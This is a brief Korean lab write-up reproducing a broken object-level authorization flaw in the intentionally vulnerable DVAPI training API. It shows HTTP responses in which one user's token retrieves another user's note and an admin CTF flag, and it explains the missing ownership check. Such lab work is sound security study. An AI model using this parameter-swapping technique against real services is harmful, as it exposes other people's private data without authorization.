# payatu/DVAPI — GET /api/getNote?username=

A, B 각각 가입·로그인 후 서로 다른 note 게시(JWT 안의 userId/username도 서로 다름).

## (1) 무토큰

```
HTTP/1.1 401 Unauthorized
Content-Type: application/json; charset=utf-8

{"status":"error","message":"Authentication failed. No token supplied"}
```

## (2) A 토큰 -> username=A

A 본인의 note가 정상적으로 반환됨.

## (3) A 토큰 -> username=B (BOLA 재현)

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"status":"success","note":"SECRET-NOTE-OF-B"}
```

추가로 `username=admin`으로 조회하면 `flag{bola_15_ev3rywh3r3}`까지 노출됐다. 원인은 토큰만 검증하고(`verifyToken`) 쿼리 파라미터 `username`과 토큰 안의 사용자를 비교하지 않기 때문이다. `Solution/dvapi-solution.md`가 이 흐름을 그대로 문서화하고 있다.
